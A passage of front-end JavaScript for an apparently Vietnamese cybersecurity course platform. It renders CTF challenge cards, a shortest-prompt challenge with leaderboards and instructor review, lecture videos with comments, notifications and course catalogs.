    <div class="seg" role="group" aria-label="Phần">${[['all', 'Tất cả'], ...cats.map(k => [k, CT_CAT[k] || k])].map(o => `<button data-act="ctcat" data-v="${o[0]}" aria-pressed="${CT.cat === o[0]}">${o[1]}</button>`).join('')}</div>
    <div class="seg" role="group" aria-label="Mức độ">${[[0, 'Mọi mức'], [1, 'Dễ'], [2, 'Trung bình'], [3, 'Khó']].map(o => `<button data-act="ctlv" data-v="${o[0]}" aria-pressed="${CT.lv === o[0]}">${o[1]}</button>`).join('')}</div></div>
   <div class="stack" style="gap:16px">${list.map(c => { const n = CT.hint[c.id] || 0, lv = CT_LV[c.lv] || ['', ''];
    return `<section class="card ctf ${c.solved ? 'solved' : ''}"><div class="row between"><h3>${esc(c.t)}</h3><span class="pill ${c.solved ? 'ok' : 'acc'} num">${c.solved ? 'Đã giải' : c.pts + ' điểm'}</span></div>
     <div class="row" style="gap:6px;margin:4px 0 8px"><span class="pill">${esc(CT_CAT[c.cat] || c.cat)}</span><span class="pill ${lv[1]}">${lv[0]}</span></div>
     <p class="small">${c.d}</p>${c.cat === 'lab' ? `<div style="margin:8px 0"><a class="btn ghost sm" href="#/lab">${ic('term')}Mở Lab terminal</a></div>` : c.term ? termBox(c, cid) : c.puz ? `<pre class="puz" style="white-space:pre;overflow-x:auto;margin:8px 0">${esc(c.puz)}</pre>` : ''}
     ${c.h.length ? `<div class="stack tight" style="margin:6px 0">${c.h.slice(0, n).map((h, i) => `<p class="note small" style="margin:0"><strong>Gợi ý ${i + 1}.</strong> ${h}</p>`).join('')}${n < c.h.length && !c.solved ? `<div><button class="btn ghost sm" data-act="cthint" data-id="${c.id}">${ic('target')}Xem gợi ý ${n + 1}/${c.h.length}</button></div>` : ''}</div>` : ''}
     <form class="row" data-form="flag" data-c="${esc(cid)}" data-id="${c.id}" style="flex-wrap:nowrap"><input type="text" aria-label="Flag cho ${esc(c.t)}" placeholder="EDU{...}" autocomplete="off" autocapitalize="off" spellcheck="false" style="flex:1"><button class="btn">${c.solved ? 'Nộp lại' : 'Nộp'}</button></form>${c.solved ? '<span class="xs muted">Đã giải — làm lại và nộp lại thoải mái, không cộng thêm điểm.</span>' : (ctfMsg[c.id] ? `<span class="small" style="color:var(--bad)">${esc(ctfMsg[c.id])}</span>` : '')}</section>`; }).join('') || '<div class="card empty">Không có bài nào khớp bộ lọc.</div>'}</div></div>`;
}
const ctfCards = items => `<div class="grid g2">${items.map(c => `<section class="card ctf ${c.solved ? 'solved' : ''}"><div class="row between"><h3>${esc(c.t)}</h3><span class="pill ${c.solved ? 'ok' : 'warn'} num">${c.solved ? 'Đã giải' : c.pts + ' điểm'}</span></div>
    <p class="small">${c.d}</p>${c.puz ? `<div class="puz">${esc(c.puz)}</div>` : ''}
    <form class="row" data-form="flag" data-id="${c.id}" style="flex-wrap:nowrap"><input type="text" aria-label="Flag cho ${esc(c.t)}" placeholder="EDU{...}" autocomplete="off" autocapitalize="off" spellcheck="false" style="flex:1"><button class="btn">${c.solved ? 'Nộp lại' : 'Nộp'}</button></form>${c.solved ? '<span class="xs muted">Đã giải — làm lại và nộp lại thoải mái, không cộng thêm điểm.</span>' : (ctfMsg[c.id] ? `<span class="small" style="color:var(--bad)">${esc(ctfMsg[c.id])}</span>` : '')}</section>`).join('')}</div>`;
function vCtf() {
  const cc = curCourse(); if (cc && CTFC.has(cc.id)) { if (cc.kind !== 'ctf') return vCtfX(cc.id); if (!need('ctf', () => api('ctf'))) return skeleton('CTF'); return D.ctf ? vCtfX(cc.id, D.ctf) : skeleton('CTF'); }
  if (!need('ctf', () => api('ctf'))) return skeleton('CTF');
  const C = D.ctf; if (!C) return skeleton('CTF');
  const got = C.items.reduce((s, c) => s + (c.solved ? c.pts : 0), 0);
  return `<div class="page"><div class="page-head"><div><h1>CTF</h1><p class="sub">Flag có dạng <code>EDU{...}</code>, không phân biệt hoa thường.${(curCourse() || {}).kind === 'ctf' ? ' Mọi thử thách giải được ngay trên máy của bạn.' : ' Một số thử thách cần dùng <a href="#/lab">Lab terminal</a>.'}</p></div><span class="pill acc num">${got}/${C.max} điểm</span></div>
  <div class="grid g2">${C.items.map(c => `<section class="card ctf ${c.solved ? 'solved' : ''}"><div class="row between"><h3>${esc(c.t)}</h3><span class="pill ${c.solved ? 'ok' : 'warn'} num">${c.solved ? 'Đã giải' : c.pts + ' điểm'}</span></div>
    <p class="small">${c.d}</p>${c.puz ? `<div class="puz">${esc(c.puz)}</div>` : ''}
    <form class="row" data-form="flag" data-id="${c.id}" style="flex-wrap:nowrap"><input type="text" aria-label="Flag cho ${esc(c.t)}" placeholder="EDU{...}" autocomplete="off" autocapitalize="off" spellcheck="false" style="flex:1"><button class="btn">${c.solved ? 'Nộp lại' : 'Nộp'}</button></form>${c.solved ? '<span class="xs muted">Đã giải — làm lại và nộp lại thoải mái, không cộng thêm điểm.</span>' : (ctfMsg[c.id] ? `<span class="small" style="color:var(--bad)">${esc(ctfMsg[c.id])}</span>` : '')}</section>`).join('')}</div></div>`;
}

/* ---------- Prompt Challenge: bài cá nhân, xếp hạng prompt hợp lệ ngắn nhất ---------- */
const PR = { lv: 1, board: 'all', res: null, drafts: null };
const prTok = s => (String(s || '').normalize('NFC').toLowerCase().match(/[\p{L}\p{N}\p{M}]+|[^\s\p{L}\p{N}\p{M}]/gu) || []);
const prLen = s => [...String(s || '').normalize('NFC').trim()].length;
const prBanned = (L, p) => { const t = String(p || '').normalize('NFC').toLowerCase(), k = new Set(prTok(p)); return L.banned.filter(w => k.has(w) || (!/[\p{L}\p{N}]/u.test(w) && t.includes(w))); };
const prTime = t => new Date(t).toLocaleTimeString('vi-VN');
const prKey = () => 'th-prompt:' + (ME ? ME.username : '');
function prDrafts() { if (!PR.drafts) { try { PR.drafts = JSON.parse(localStorage.getItem(prKey()) || '{}'); } catch (e) { PR.drafts = {}; } } return PR.drafts; }
function prSave() { const p = $('#pr-p'); if (!p) return; prDrafts()[PR.lv] = { p: p.value }; try { localStorage.setItem(prKey(), JSON.stringify(PR.drafts)); } catch (e) {} }
function prLive() {
  const p = $('#pr-p'); if (!p || !D.prompt) return; const L = D.prompt.levels[PR.lv - 1], bad = prBanned(L, p.value), btn = $('#pr-go');
  $('#pr-len').textContent = prLen(p.value) + ' ký tự';
  $('#pr-ban').innerHTML = !p.value.trim() ? '' : bad.length ? `<span class="pr-bad">Có từ bị cấm, chưa nộp được: ${bad.map(w => `<code>${esc(w)}</code>`).join(' ')}</span>` : '<span class="pr-ok">Không có từ bị cấm</span>';
  if (btn) btn.disabled = !D.prompt.open || !p.value.trim() || bad.length > 0;
}
async function prSubmit() {
  prSave(); const L = D.prompt.levels[PR.lv - 1], d = prDrafts()[PR.lv] || {};
  try { PR.res = await api('prompt', { level: L.n, prompt: d.p || '' }); PR.res.lv = L.n; toast(`Đã nộp Level ${L.n}: ${PR.res.chars} ký tự`); D.prompt = await api('prompt'); }
  catch (e) { PR.res = { lv: L.n, err: e.message }; }
  render(); const r = $('#pr-res'); if (r) r.scrollIntoView({ block: 'nearest' });
}
setInterval(() => { if (ME && route === 'prompt-ai' && ME.role !== 'admin' && D.prompt && !document.hidden) api('prompt').then(v => { const lock = v.open !== D.prompt.open; D.prompt = v; if (lock) { prSave(); render(); return; } const b = $('#pr-board'); if (b) b.innerHTML = prBoard(); }).catch(() => {}); }, 20000);
function prBoard() {
  const d = D.prompt, n = d.levels.length;
  if (PR.board === 'all') return d.overall.length ? `<div class="tbl-wrap"><table><thead><tr><th class="r">#</th><th>Học viên</th><th class="r">Số level</th><th class="r">Tổng ký tự</th>${d.levels.map(x => `<th class="r">L${x.n}</th>`).join('')}</tr></thead><tbody>
    ${d.overall.map(u => `<tr class="${u.me ? 'pr-me' : ''}"><td class="r num">${u.rank}</td><td><strong>${esc(u.name)}</strong>${u.me ? ' <span class="muted xs">(bạn)</span>' : ''}<div class="xs muted">${esc(u.className || '')}</div></td><td class="r num">${u.solved}/${n}</td><td class="r num"><strong>${u.total}</strong></td>${d.levels.map(x => `<td class="r num ${u.per[x.n] ? '' : 'muted'}">${u.per[x.n] || '·'}</td>`).join('')}</tr>`).join('')}</tbody></table></div>
    <p class="xs muted" style="margin:10px 0 0">Xếp theo số level đã nộp (nhiều hơn đứng trên), rồi tổng số ký tự (ít hơn đứng trên), rồi thời điểm nộp (sớm hơn đứng trên).</p>` : '<p class="muted small">Chưa có ai nộp bài.</p>';
  const rows = d.boards[PR.board] || [], L = d.levels[+PR.board - 1];
  return `<div class="pr-target sm">${esc(L.target)}</div>` + (rows.length ? `<div class="tbl-wrap"><table><thead><tr><th class="r">#</th><th>Học viên</th><th class="r">Ký tự</th><th>Lúc nộp</th><th>Prompt</th></tr></thead><tbody>
    ${rows.map(x => `<tr class="${x.me ? 'pr-me' : ''}"><td class="r num">${x.rank}</td><td><strong>${esc(x.name)}</strong></td><td class="r num"><strong>${x.chars}</strong></td><td class="small muted num">${prTime(x.t)}</td><td class="pr-cell">${x.prompt != null ? `<div class="pr-code">${esc(x.prompt)}</div>` : '<span class="xs muted">Ẩn cho tới khi giảng viên công bố</span>'}</td></tr>`).join('')}</tbody></table></div>` : '<p class="muted small">Chưa có ai nộp level này.</p>');
}
function vPrompt() {
  if (ME.role === 'admin') return vPromptAdmin();
  if (!need('prompt', () => api('prompt'))) return skeleton('Prompt Challenge');
  const d = D.prompt; if (!d) return skeleton('Prompt Challenge');
  const L = d.levels[PR.lv - 1], mine = d.mine[L.n] || {}, dr = prDrafts()[L.n] || {}, done = d.levels.filter(x => (d.mine[x.n] || {}).chars).length, res = PR.res && PR.res.lv === L.n ? PR.res : null;
  const resHtml = !res ? '' : res.err ? `<div class="err">${esc(res.err)}</div>` : `<div class="note ok"><strong>Đã nộp</strong> lúc ${prTime(res.t)}: prompt ${res.chars} ký tự, hiện xếp hạng ${res.rank}/${res.of} ở Level ${L.n}. Bài này thay cho bài nộp trước của bạn.</div>`;
  return `<div class="page"><div class="page-head"><div><h1>Prompt Challenge</h1><p class="sub">Bài cá nhân. Viết prompt để AI xuất ra <strong>chính xác</strong> câu mẫu, không thừa không thiếu, và trong prompt không có từ nào trùng với câu mẫu. Chạy thử trên AI cho chắc, rồi dán prompt vào đây và nộp. <strong>Prompt càng ngắn, nộp càng sớm, xếp hạng càng cao.</strong></p></div><span class="pill acc num">Đã nộp ${done}/${d.levels.length} level</span></div>
  ${d.open ? '' : '<div class="err" style="margin-bottom:16px"><strong>Đã khóa nộp bài.</strong> Bài cuối cùng bạn nộp ở mỗi level là bài được chấm.</div>'}
  <div class="pr-grid">
    <nav class="card pr-levels" aria-label="Chọn level">${d.levels.map(x => { const m = d.mine[x.n] || {}; return `<button type="button" class="pr-lv ${x.n === L.n ? 'on' : ''} ${m.chars ? 'done' : ''}" data-act="prlv" data-n="${x.n}" ${x.n === L.n ? 'aria-current="true"' : ''}><span class="n">${m.chars ? ic('check') : 'L' + x.n}</span><span class="t">${esc(x.target.replace(/\n/g, ' ⏎ '))}</span><span class="s num">${m.chars ? m.chars + ' ký tự' : ''}</span></button>`; }).join('')}</nav>
    <section class="card stack">
      <div class="row between"><h2 style="margin:0">Level ${L.n}</h2>${mine.chars ? `<span class="pill ok num">Đang tính: ${mine.chars} ký tự · hạng ${mine.rank}/${mine.of}</span>` : mine.attempts ? '<span class="pill warn">Bài bị giảng viên loại, hãy nộp lại</span>' : '<span class="pill num">Chưa nộp</span>'}</div>
      <div><div class="pr-lbl">Câu mẫu AI phải xuất ra</div><div class="pr-target">${esc(L.target)}</div></div>
      <div><div class="pr-lbl">Từ bị cấm trong prompt <span class="muted">(không phân biệt hoa thường; số và ký hiệu cũng tính là từ)</span></div><div class="pr-ban">${L.banned.map(w => `<code>${esc(w)}</code>`).join('')}</div>${L.note ? `<p class="small" style="margin:8px 0 0;color:var(--warn)">${esc(L.note)}</p>` : ''}</div>
      <form data-form="prompt" class="stack">
        <label class="field"><span class="pr-lbl">Dán prompt của bạn <b id="pr-len" class="pr-len"></b></span><textarea id="pr-p" rows="6" maxlength="3000" spellcheck="false" ${d.open ? '' : 'readonly'} placeholder="Dán prompt đã chạy thử thành công trên AI vào đây">${esc(dr.p || '')}</textarea></label>
        <div class="row between" style="align-items:center"><div id="pr-ban" class="small"></div><button id="pr-go" class="btn" ${d.open ? '' : 'disabled'}>${mine.chars ? 'Nộp lại' : 'Nộp'} Level ${L.n}</button></div>
      </form>
      <div id="pr-res">${resHtml}</div>
      ${mine.prompt ? `<div><div class="pr-lbl">Bài đang được tính (nộp lúc ${prTime(mine.t)}, ${mine.chars} ký tự)</div><div class="pr-code">${esc(mine.prompt)}</div></div>` : ''}
      <p class="xs muted" style="margin:0">Được nộp lại nhiều lần tới khi giảng viên khóa; <strong>bài nộp sau cùng</strong> của mỗi level là bài được tính, kèm thời điểm nộp của bài đó. Số ký tự đếm trên prompt đã bỏ khoảng trắng đầu và cuối. Giảng viên sẽ chạy lại prompt; prompt không cho ra đúng câu mẫu sẽ bị loại.</p>
    </section>
  </div>
  <section class="card" style="margin-top:16px"><div class="row between" style="margin-bottom:12px"><h2 style="margin:0">Xếp hạng</h2><span class="xs muted">Tự cập nhật mỗi 20 giây</span></div>
    <div class="pr-tabs">${[['all', 'Tổng']].concat(d.levels.map(x => [String(x.n), 'L' + x.n])).map(([k, v]) => `<button type="button" class="btn sm ${PR.board === k ? '' : 'ghost'}" data-act="prboard" data-k="${k}">${v}</button>`).join('')}</div>
    <div id="pr-board">${prBoard()}</div></section></div>`;
}
function vPromptAdmin() {
  if (!need('aprompt', () => api('admin/prompt'))) return skeleton('Prompt Challenge');
  const d = D.aprompt; if (!d) return skeleton('Prompt Challenge'); const n = d.levels.length;
  return `<div class="page"><div class="page-head"><div><h1>Prompt Challenge</h1><p class="sub">Học viên dán prompt và nộp ở mục <strong>Thử thách → Prompt Challenge</strong>; máy chặn prompt có từ bị cấm. Mỗi level tính bài nộp sau cùng của từng người, xếp theo độ dài rồi thời điểm nộp. Hãy chạy lại các prompt dẫn đầu; prompt không ra đúng câu mẫu thì bấm <strong>Loại</strong> (bài trước đó của người đó sẽ được tính thay).</p></div>
    <div class="row"><button class="btn ghost sm" data-act="prref">${ic('refresh')}Làm mới</button><a class="btn ghost sm" href="api/admin/prompt.csv">Tải CSV</a></div></div>
  <section class="card row between" style="margin-bottom:16px"><div class="row" style="gap:18px">
    <span>Nộp bài: <span class="pill ${d.cfg.open ? 'ok' : 'bad'}">${d.cfg.open ? 'Đang mở' : 'Đã khóa'}</span></span><button class="btn sm ${d.cfg.open ? 'danger' : ''}" data-act="prcfg" data-k="open">${d.cfg.open ? 'Khóa nộp bài' : 'Mở lại nộp bài'}</button>
    <span>Prompt của người khác: <span class="pill ${d.cfg.reveal ? 'ok' : ''}">${d.cfg.reveal ? 'Công khai' : 'Đang ẩn'}</span></span><button class="btn sm ghost" data-act="prcfg" data-k="reveal">${d.cfg.reveal ? 'Ẩn lại' : 'Công bố cho học viên xem'}</button></div>
    <span class="small muted">${d.overall.length} học viên đã nộp · ${d.subs.length} lượt nộp</span></section>
  <div class="split" style="align-items:start">
    <section class="card"><h2>Xếp hạng tổng</h2>${d.overall.length ? `<div class="tbl-wrap"><table><thead><tr><th class="r">#</th><th>Học viên</th><th class="r">Số level</th><th class="r">Tổng ký tự</th></tr></thead><tbody>${d.overall.map(u => `<tr><td class="r num">${u.rank}</td><td><strong>${esc(u.name)}</strong><div class="xs muted">${esc(u.username)} · ${esc(u.className)}</div></td><td class="r num">${u.solved}/${n}</td><td class="r num"><strong>${u.total}</strong></td></tr>`).join('')}</tbody></table></div>` : '<p class="muted small">Chưa có bài nộp.</p>'}</section>
    <section class="card"><h2>Ngắn nhất từng level</h2><div class="tbl-wrap"><table><thead><tr><th>Level</th><th>Dẫn đầu</th><th class="r">Ký tự</th><th class="r">Số người nộp</th></tr></thead><tbody>
      ${d.levels.map(L => { const x = d.leaders[L.n]; return `<tr><td class="mono">L${L.n}</td><td>${x ? esc(x.top[0].name) : '<span class="muted">—</span>'}</td><td class="r num">${x ? x.top[0].chars : ''}</td><td class="r num">${x ? x.n : 0}</td></tr>`; }).join('')}</tbody></table></div></section></div>
  <section class="card" style="margin-top:16px"><h2>Bài nộp gần nhất</h2><div class="tbl-wrap"><table><thead><tr><th>Lúc</th><th>Học viên</th><th>Lv</th><th class="r">Ký tự</th><th>Trạng thái</th><th>Prompt</th><th></th></tr></thead><tbody>
    ${d.subs.map(x => `<tr style="${x.rejected || !x.counted ? 'opacity:.55' : ''}"><td class="small muted num">${prTime(x.t)}</td><td><strong>${esc(x.name)}</strong><div class="xs muted">${esc(x.username)}</div></td><td class="mono">L${x.level}</td><td class="r num">${x.chars}</td>
      <td>${x.rejected ? '<span class="pill warn">Bị loại</span>' : x.counted ? '<span class="pill ok">Đang tính</span>' : '<span class="pill">Bài cũ</span>'}</td><td class="pr-cell"><div class="pr-code">${esc(x.prompt)}</div></td>
      <td><button class="btn sm ${x.rejected ? 'ghost' : 'danger'}" data-act="prrej" data-id="${x.id}" data-v="${x.rejected ? 0 : 1}">${x.rejected ? 'Khôi phục' : 'Loại'}</button></td></tr>`).join('') || '<tr><td colspan="7" class="muted">Chưa có bài nộp.</td></tr>'}</tbody></table></div></section></div>`;
}

/* ---------- lộ trình học ---------- */
const RM = window.DEFENSE_ROADMAP || { phases: [], plan: [], modules: {}, community: [] };
const learnedSet = () => new Set(D.ov ? D.ov.progress.learned || [] : []);
function modAcc(m) { const x = D.ov && D.ov.stats.mods[m]; return x && x[1] ? { p: pct(x[0], x[1]), r: x[0], n: x[1] } : null; }
const PRACTICE_ROUTE = { lab: '#/lab', 'tinh-huong': '#/tinh-huong', ctf: '#/ctf' };
/* ---------- video bài giảng: lấy từ máy chủ theo khóa học, có bình luận ---------- */
const courseKey = id => 'course:' + id;
const loadCourse = id => () => api('course?id=' + encodeURIComponent(id));
const ytEmbed = v => `<div class="yt"><iframe class="yt-frame" src="https://www.youtube-nocookie.com/embed/${v.yt}?rel=0" title="${esc(v.title)}" allow="accelerometer; clipboard-write; encrypted-media; gyroscope; picture-in-picture; web-share" referrerpolicy="strict-origin-when-cross-origin" allowfullscreen></iframe></div>`;
// Trang video không render lại toàn bộ khi bình luận hay đánh dấu đã xem, để video đang phát không bị tải lại.
const CMT = { vid: '', items: null, reply: '', draft: '', rdraft: '', focus: '' };
function vVideo() {
  const c = curCourse(); if (!c) return skeleton('Bài giảng');
  if (!need(courseKey(c.id), loadCourse(c.id))) return skeleton(c.kind === 'defense' ? 'Video bài giảng' : 'Bài giảng');
  const d = D[courseKey(c.id)]; if (!d) return skeleton('Bài giảng');
  const vs = d.videos, v = vs.find(x => x.id === arg) || vs[0];
  const head = `<div class="page-head"><div><h1>${c.kind === 'defense' ? 'Video bài giảng' : esc(c.name)}</h1><p class="sub">${c.kind === 'defense' ? 'Xem video bài giảng rồi luyện tập ngay trên hệ thống.' : esc(c.desc || 'Bài giảng video của khóa học.')}</p></div>${ME.role === 'admin' ? `<a class="btn ghost" href="#/khoa-hoc/${c.id}">${ic('plus')}Quản lý video</a>` : ''}</div>`;
  if (!v) return `<div class="page">${head}<section class="card empty">Khóa học chưa có video nào.${ME.role === 'admin' ? ` <a href="#/khoa-hoc/${c.id}">Thêm video</a>` : ' Giảng viên sẽ bổ sung sớm.'}</section></div>`;
  if (CMT.vid !== v.id) { CMT.vid = v.id; CMT.items = null; CMT.reply = ''; loadCmt(v.id); }
  const done = vs.filter(x => x.done).length;
  return `<div class="page">${head}
   <div class="split">
    <div class="stack loose">
     <section class="card flush vid-main">${ytEmbed(v)}
      <div class="vid-info">${v.topic ? `<span class="pill acc">${esc(v.topic)}</span>` : ''}<h2>${esc(v.title)}</h2>${v.desc ? `<p class="muted" style="white-space:pre-line">${esc(v.desc)}</p>` : ''}
       <div class="row" id="vid-meta">${vidMeta(v, d)}</div>
       <a class="small" href="https://www.youtube.com/watch?v=${v.yt}" target="_blank" rel="noopener">Mở trên YouTube</a></div></section>
     <section class="card" id="cmt" aria-live="polite">${cmtHtml()}</section>
    </div>
    <section class="card"><div class="card-h"><h2>Danh sách bài</h2><span class="xs muted num">${ME.role === 'admin' ? vs.length + ' video' : `Đã xem ${done}/${vs.length}`}</span></div>
     ${ME.role === 'admin' ? '' : `<div class="bar ok" style="margin:-4px 0 14px"><i style="width:${vs.length ? done / vs.length * 100 : 0}%"></i></div>`}
     <div class="vid-list">${vs.map((x, i) => `<a href="#/video/${x.id}" ${x.id === v.id ? 'aria-current="true"' : ''}><img src="https://i.ytimg.com/vi/${x.yt}/mqdefault.jpg" alt="" loading="lazy"><span><strong>${i + 1}. ${esc(x.title)}</strong><span class="xs muted">${x.done ? '✓ Đã xem · ' : ''}${esc(x.topic || '')}${x.comments ? ` · ${x.comments} bình luận` : ''}</span></span></a>`).join('')}</div></section>
   </div></div>`;
}
function vidMeta(v, d) {
  if (ME.role === 'admin') return '';
  const c = curCourse(), next = c && c.kind === 'defense' ? [['lo-trinh', 'Mở lộ trình'], ['thi-thu', 'Làm bài thi thử']] : c && rmOf(c) ? [['lo-trinh', 'Mở lộ trình']] : [];
  return `<button class="btn ${v.done ? 'ghost' : ''}" data-act="viddone" data-id="${v.id}">${ic('check')}${v.done ? 'Đã xem' : `Đánh dấu đã xem (+${d.videoPts} XP)`}</button>${next.map(n => `<a class="btn ghost" href="#/${n[0]}">${n[1]}</a>`).join('')}`;
}
function loadCmt(vid) { api('comments?vid=' + encodeURIComponent(vid)).then(r => { if (CMT.vid !== vid) return; CMT.items = r.items; paintCmt(); }).catch(e => toast(e.message)); }
function paintCmt() {
  const el = $('#cmt'); if (!el) return; el.innerHTML = cmtHtml();
  const hl = query.get('c'); if (hl) { const t = document.getElementById('c-' + hl); if (t) { t.classList.add('hl'); t.scrollIntoView({ block: 'center' }); query.delete('c'); } }
  if (CMT.focus) { const f = document.getElementById(CMT.focus); if (f) { f.focus(); f.selectionStart = f.selectionEnd = f.value.length; } CMT.focus = ''; }
}
function cmtHtml() {
  if (!CMT.items) return '<div class="card-h"><h2>Bình luận</h2></div><p class="muted small">Đang tải bình luận…</p>';
  const all = CMT.items, top = all.filter(c => !c.parent).sort((a, b) => b.t - a.t), kids = id => all.filter(c => c.parent === id).sort((a, b) => a.t - b.t);
  const one = (c, isKid) => `<div class="cmt ${isKid ? 'kid' : ''}" id="c-${c.id}"><span class="avatar">${c.del ? '' : esc(initials(c.name))}</span><div class="grow">
     ${c.del ? '<p class="muted small"><em>Bình luận đã bị xóa.</em></p>' : `<div class="cmt-h"><strong>${esc(c.name)}</strong>${c.role === 'admin' ? '<span class="pill acc">Giảng viên</span>' : ''}<span class="xs muted">${ago(c.t)}</span></div><p class="cmt-t">${esc(c.text)}</p>
     <div class="cmt-a">${isKid ? '' : `<button data-act="cmtreply" data-id="${c.id}">Trả lời</button>`}${c.mine || ME.role === 'admin' ? `<button data-act="cmtdel" data-id="${c.id}">${delArmed === 'c' + c.id ? 'Bấm lần nữa để xóa' : 'Xóa'}</button>` : ''}</div>`}
     ${isKid ? '' : kids(c.id).map(k => one(k, true)).join('')}
     ${!isKid && CMT.reply === c.id ? `<form class="cmt-form" data-form="cmt" data-parent="${c.id}"><textarea id="cmt-r" rows="2" maxlength="2000" placeholder="Viết câu trả lời…" aria-label="Trả lời bình luận">${esc(CMT.rdraft)}</textarea><div class="row"><button class="btn sm">Gửi</button><button type="button" class="btn ghost sm" data-act="cmtreply" data-id="">Hủy</button></div></form>` : ''}</div></div>`;
  return `<div class="card-h"><h2>Bình luận <span class="muted num" style="font-weight:400">${all.filter(c => !c.del).length}</span></h2></div>
   <form class="cmt-form" data-form="cmt" data-parent=""><textarea id="cmt-n" rows="3" maxlength="2000" placeholder="${ME.role === 'admin' ? 'Viết bình luận hoặc giải đáp…' : 'Đặt câu hỏi hoặc chia sẻ ghi chú về bài giảng này…'}" aria-label="Viết bình luận">${esc(CMT.draft)}</textarea>
    <div class="row between"><span class="xs muted">${ME.role === 'admin' ? 'Học viên trong khóa sẽ thấy bình luận này. Gõ @all để báo cả lớp.' : 'Giảng viên sẽ nhận được thông báo.'}</span><button class="btn sm">${ic('msg')}Gửi bình luận</button></div></form>
   <div class="cmt-list">${top.map(c => one(c, false)).join('') || '<p class="muted small">Chưa có bình luận. Hãy là người đầu tiên đặt câu hỏi.</p>'}</div>`;
}

/* ---------- thông báo (chuông) ---------- */
const NOTIF = { items: [], unread: 0, open: false };
const bellBtn = () => `<button class="icon-btn bell" data-act="bell" aria-label="Thông báo${NOTIF.unread ? `, ${NOTIF.unread} chưa đọc` : ''}" aria-haspopup="dialog">${ic('bell')}<span class="bell-n" ${NOTIF.unread ? '' : 'hidden'}>${NOTIF.unread > 9 ? '9+' : NOTIF.unread}</span></button>`;
function paintBell() {
  document.querySelectorAll('.bell').forEach(b => { b.setAttribute('aria-label', 'Thông báo' + (NOTIF.unread ? `, ${NOTIF.unread} chưa đọc` : '')); const n = b.querySelector('.bell-n'); n.hidden = !NOTIF.unread; n.textContent = NOTIF.unread > 9 ? '9+' : NOTIF.unread; });
  let host = $('#notif-root'); if (!host) { host = document.createElement('div'); host.id = 'notif-root'; document.body.appendChild(host); }
  host.innerHTML = NOTIF.open && ME ? `<div class="notif-scrim" data-act="bellclose"></div><div class="notif-pop" role="dialog" aria-label="Thông báo">
    <div class="row between notif-h"><h3>Thông báo</h3>${NOTIF.unread ? '<button class="btn ghost sm" data-act="notifall">Đánh dấu đã đọc hết</button>' : ''}</div>
    <div class="notif-list">${NOTIF.items.map(n => `<button class="notif ${n.read ? '' : 'new'}" data-act="notifgo" data-id="${n.id}" data-link="${esc(n.link)}"><span class="dot" aria-hidden="true"></span><span class="grow"><span class="notif-t">${esc(n.text)}</span><span class="xs muted">${ago(n.t)}</span></span></button>`).join('') || '<p class="empty">Chưa có thông báo nào.</p>'}</div></div>` : '';
}
function loadNotifs() { if (!ME || ME.mustChange) return; api('notifs').then(r => { NOTIF.items = r.items; NOTIF.unread = r.unread; paintBell(); }).catch(() => {}); }
setInterval(() => { if (ME && !document.hidden) loadNotifs(); }, 45000);
document.addEventListener('visibilitychange', () => { if (!document.hidden && ME) loadNotifs(); });

/* ---------- khóa học: học viên ---------- */
function vMyCourses() {
  if (!need('catalog', () => api('catalog').then(r => r.courses))) return skeleton('Khóa học');
  const all = D.catalog || [], cur = curCourse();
  const mine = all.filter(c => c.enrolled), disc = all.filter(c => !c.enrolled && (c.free || c.codeJoin));
  const kic = c => c.kind === 'defense' ? 'shield' : c.kind === 'ctf' ? 'flag' : 'book';
  const band = (c, badge) => `<div class="crs-band k-${esc(c.kind || 'basic')}"><span class="crs-ic">${ic(kic(c))}</span><span class="crs-badges">${badge}</span></div>`;
  const meta = c => `<div class="crs-meta">${c.videos ? `<span>${ic('play')}${c.videos} video</span>` : ''}<span>${ic('users')}${c.students} học viên</span></div>`;
  const mineCard = c => `<section class="crs-card ${cur && cur.id === c.id ? 'cur' : ''}">
     ${band(c, `${cur && cur.id === c.id ? '<span class="pill ok">Đang học</span>' : '<span class="pill ok">Đã tham gia</span>'}`)}
     <div class="crs-body"><span class="pill crs-tag">${crsTag(c)}</span><h2>${esc(c.name)}</h2>${c.desc ? `<p class="muted small">${esc(c.desc)}</p>` : ''}
      ${c.videos ? `<div class="stack tight"><div class="row between xs muted"><span>Video đã xem</span><span class="num">${c.done}/${c.videos}</span></div>${bar(c.videos ? c.done / c.videos * 100 : 0, 'ok')}</div>` : ''}
      ${c.classes && c.classes.length ? `<p class="xs muted">Lớp: ${esc(c.classes.join(', '))}</p>` : ''}
      <div class="crs-foot"><button class="btn" data-act="gocourse" data-id="${c.id}" data-to="gioi-thieu">Vào học ${ic('arrow')}</button></div></div></section>`;
  const discCard = c => `<section class="crs-card">
     ${band(c, c.free ? '<span class="pill ok">Miễn phí</span>' : `<span class="pill lock-pill">${ic('lock')}Cần mã lớp</span>`)}
     <div class="crs-body"><span class="pill crs-tag">${crsTag(c)}</span><h2>${esc(c.name)}</h2>${c.desc ? `<p class="muted small">${esc(c.desc)}</p>` : ''}
      ${meta(c)}
      <div class="crs-foot">${c.free ? `<button class="btn" data-act="joinfree" data-id="${c.id}">${ic('plus')}Tham gia miễn phí</button>` : `<button class="btn ghost" data-act="joincode">${ic('lock')}Nhập mã để tham gia</button>`}</div></div></section>`;
  return `<div class="page"><div class="page-head"><div><h1>Khóa học</h1><p class="sub">Vào các khóa bạn đã tham gia, tự tham gia khóa đang mở <strong>miễn phí</strong>, hoặc nhập <strong>mã lớp</strong> cho khóa riêng.</p></div></div>
   ${mine.length ? `<h2 class="sec-h">Khóa của bạn</h2><div class="crs-grid">${mine.map(mineCard).join('')}</div>` : '<section class="card empty">Bạn chưa tham gia khóa nào. Chọn một khóa miễn phí bên dưới, hoặc nhập mã lớp để bắt đầu.</section>'}
   ${disc.length ? `<h2 class="sec-h">Khám phá khóa học khác</h2><div class="crs-grid">${disc.map(discCard).join('')}</div>` : ''}
   <form class="card stack jn-form" data-form="join" style="max-width:560px"><h2>Tham gia bằng mã lớp</h2>
    <label class="field" for="jn-c">Mã lớp<span class="hint">Giảng viên gửi cho bạn. Phân biệt chữ hoa, chữ thường.</span><input type="text" id="jn-c" autocomplete="off" autocapitalize="off" spellcheck="false" required></label>
    <div><button class="btn">${ic('plus')}Tham gia</button></div></form></div>`;
}

/* ---------- khóa học: giảng viên ---------- */
const loadAdminCourses = () => api('admin/courses').then(r => r.courses);
// Khóa học: 4 chỉ số, thẻ khóa cao bằng nhau (mô tả, số lớp/học viên/tài liệu/video, tính năng có trong khóa), form tạo khóa ẩn sau nút.
let CRS_NEW = false;
function vCourses() {
  if (!need('acourses', loadAdminCourses)) return skeleton('Khóa học');
